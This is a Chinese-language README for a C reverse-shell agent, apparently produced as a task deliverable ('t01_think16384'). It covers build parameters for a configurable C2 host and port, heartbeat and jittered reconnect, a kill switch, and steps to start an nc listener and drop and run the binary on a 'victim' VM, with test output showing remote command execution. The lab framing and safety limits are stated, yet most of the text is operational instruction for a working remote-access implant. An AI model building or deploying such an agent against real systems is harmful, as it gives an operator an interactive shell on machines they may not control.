# t01_agent — Linux 反向 Shell（隔离实验环境）

C 语言反向 shell agent，任务编号 `t01_think16384`。默认目标 `10.10.10.20:4444/TCP`，
带 30s 应用层心跳、±500ms 抖动重连、`/tmp/.kill` kill switch。

仅用于自有或明确授权的隔离 VM / 靶场。默认构建不会自动运行，也不会连接任何主机，
需要手动执行二进制才会发起出站连接。

## 文件

| 文件 | 说明 |
|---|---|
| `t01_agent.c` | 源码（单文件，无第三方依赖） |
| `Makefile` | 构建脚本，所有参数可在命令行覆盖 |
| `lab_test.py` | 本机回环端到端自检（连接 / 执行 / 心跳 / 重连 / kill switch） |
| `t01_agent` | 当前交付二进制：静态链接，按规格编译为 `10.10.10.20:4444`、心跳 30s |

## 行为清单

| 类别 | 具体行为 |
|---|---|
| 网络（出站） | 主动 TCP 连接 `10.10.10.20:4444`；源端口为内核分配的临时端口 |
| 网络（监听） | 无。不 `bind`/`listen` 任何端口 |
| 网络（心跳） | 会话建立后每 `HEARTBEAT_SEC`（默认 30s）向 C2 发送 `[HB]\n`；出现在操作方终端，监听端应忽略该行 |
| 网络（重连） | 会话断开或连接失败后，等待 `RECONNECT_SEC`（默认 5s）+ 随机抖动 `±500ms` 再重连，无限重试 |
| 文件（读） | 每次循环 `stat("/tmp/.kill")`，仅探测存在性 |
| 文件（写） | agent 自身不创建、不修改、不删除任何文件 |
| 持久化 | 无。不写 cron / systemd / init / rc / ld.so.preload |
| 进程 | `fork` 一个 `/bin/sh -i` 子进程，stdin/stdout/stderr 经 pipe 桥接到 socket；断开时 `SIGKILL` 回收 |
| 信号 | `SIGPIPE` 忽略；`SIGINT`/`SIGTERM` 触发干净退出（关连接、杀子进程、返回 0） |
| 提权/隐藏 | 无。不调用 setuid、不修改权限、不做进程名伪装或反检测 |
| 退出 | `/tmp/.kill` 存在时安静退出（无输出，退出码 0）；会话中轮询间隔 ≤1s，退避等待与连接过程中同样检查 |

> 操作方通过 shell 主动执行的命令若写文件，属于操作方行为，不计入 agent 自身行为。

## 编译

依赖：`gcc`/`cc`、libc。默认参数即规格值。

```bash
make                # 动态链接，10.10.10.20:4444，心跳 30s
make static         # 静态链接（跨 VM 拷贝方便），当前交付物即此构建
make clean          # 删除 t01_agent
```

编译期参数（均可命令行覆盖）：

| 变量 | 默认值 | 说明 |
|---|---|---|
| `C2_HOST` | `10.10.10.20` | C2 地址 |
| `C2_PORT` | `4444` | C2 端口 |
| `HEARTBEAT_SEC` | `30` | 心跳间隔（秒） |
| `RECONNECT_SEC` | `5` | 重连基础间隔（秒），实际为 ±500ms 抖动后的值 |
| `KILL_FILE` | `/tmp/.kill` | kill switch 文件路径 |

示例：

```bash
make C2_HOST=192.168.56.10 C2_PORT=4444
make static C2_HOST=127.0.0.1 C2_PORT=4445 HEARTBEAT_SEC=2   # 本机快速自检
```

## 隔离 VM 测试步骤

拓扑：两台 VM 位于同一 host-only / internal 网络，无外网。
攻击方 A = `10.10.10.20`，受害方 B = 运行 agent 的 VM。

1. **A 起监听**（终端 1）：
   ```bash
   nc -lvnp 4444
   ```
   若用脚本化监听，需忽略/过滤 `[HB]` 行。
2. **B 投放并运行**（把静态二进制拷入 B）：
   ```bash
   chmod +x t01_agent
   ./t01_agent &
   ```
3. **验证命令执行**：在 A 的 nc 里输入 `id`，应看到 B 的 uid/gid 与 shell 提示符。
4. **验证心跳**：A 端每 30s 出现一行 `[HB]`（空闲时也会出现）。
5. **验证重连**：A 端 Ctrl-C 关掉 nc，`sleep 6` 后重新 `nc -lvnp 4444`，
   agent 应在约 5s ± 500ms 内重新连上；再次执行 `id` 确认新 shell 可用。
6. **验证 kill switch**：在 B 上执行 `touch /tmp/.kill`，
   agent 应在 ≤1s 内退出；`pgrep -f t01_agent` 应无输出，退出码为 0。
7. **验证无监听端口**（B 上）：
   ```bash
   ss -lntp | grep t01_agent || echo "no listening socket"
   ss -tnp  | grep t01_agent    # 仅应看到到 A:4444 的出站 ESTAB
   ```

本机回环自检（不接触真实目标，验证同一份代码路径）：

```bash
make clean && make static C2_HOST=127.0.0.1 C2_PORT=4445 HEARTBEAT_SEC=2
python3 lab_test.py 4445 2
make clean && make static          # 恢复规格构建
```

实测输出（静态构建，本机回环）：

```
PASS  initial connection
PASS  remote command execution  b"sh: 0: can't access tty; job control turned off\n# LAB_MARKER_42\n"
PASS  heartbeat [HB] x2  count=2
PASS  reconnect after drop  5.2s
PASS  shell after reconnect
PASS  kill switch exit  rc=0
RESULT: ALL PASS
```

## 清理 / 卸载

```bash
# 1. 触发 kill switch 并确认退出
touch /tmp/.kill && sleep 2
pgrep -af t01_agent || echo "agent stopped"

# 2. 兜底终止（若 agent 卡在不可中断状态）
pkill -f t01_agent || true

# 3. 删除文件
rm -f /tmp/.kill
rm -f t01_agent
```

无持久化项需要清理；如曾把二进制拷到其他路径，一并删除即可。

## 注意

明文 TCP、无加密、无认证、无持久化、无任何规避处理；仅限授权隔离环境使用，
不要指向你无权测试的主机。C2 端需容忍 `[HB]` 心跳行。
